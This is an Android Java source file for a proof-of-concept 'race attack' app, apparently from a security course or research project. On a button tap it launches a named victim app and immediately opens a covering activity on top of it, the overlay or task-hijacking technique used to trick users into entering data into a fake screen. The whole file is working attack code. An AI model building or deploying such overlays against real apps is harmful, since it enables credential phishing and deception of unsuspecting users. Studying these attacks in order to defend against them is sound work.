package com.ispm.raceattack;

import android.app.Activity;
import android.content.Intent;
import android.os.Bundle;
import android.util.Log;
import android.view.View;
import android.widget.Button;


public class MainActivity extends Activity{

	private boolean isTrans = true;

	@Override
	protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        setContentView(R.layout.home);

		final Button btn = findViewById(R.id.button);
		btn.setOnClickListener(new View.OnClickListener() {
			@Override
			public void onClick(View view) { launchAttack(); }
		});
	}

	public void launchAttack() {

		// Package name of the target/victim application
		String targetPackage = "com.victim.app";

		// Get the launch intent for the target application
		Intent attackIntent =
				getPackageManager().getLaunchIntentForPackage(targetPackage);

		if (attackIntent != null) {

			// Set the required flags
			attackIntent.addFlags(Intent.FLAG_ACTIVITY_NO_ANIMATION);
			attackIntent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
			attackIntent.addFlags(Intent.FLAG_ACTIVITY_MULTIPLE_TASK);

			// Launch the target application
			startActivity(attackIntent);

		} else {
			Log.e("RaceAttack", "Target application not found");
		}

		launchCover();
	}

	public void launchCover() {

		// Intent for the covering activity
		Intent coverIntent = new Intent(this, CoveringActivity.class);

		// Set the required flags
		coverIntent.addFlags(Intent.FLAG_ACTIVITY_NO_ANIMATION);
		coverIntent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
		coverIntent.addFlags(Intent.FLAG_ACTIVITY_MULTIPLE_TASK);

		// Launch the covering activity
		startActivity(coverIntent);
	}

}
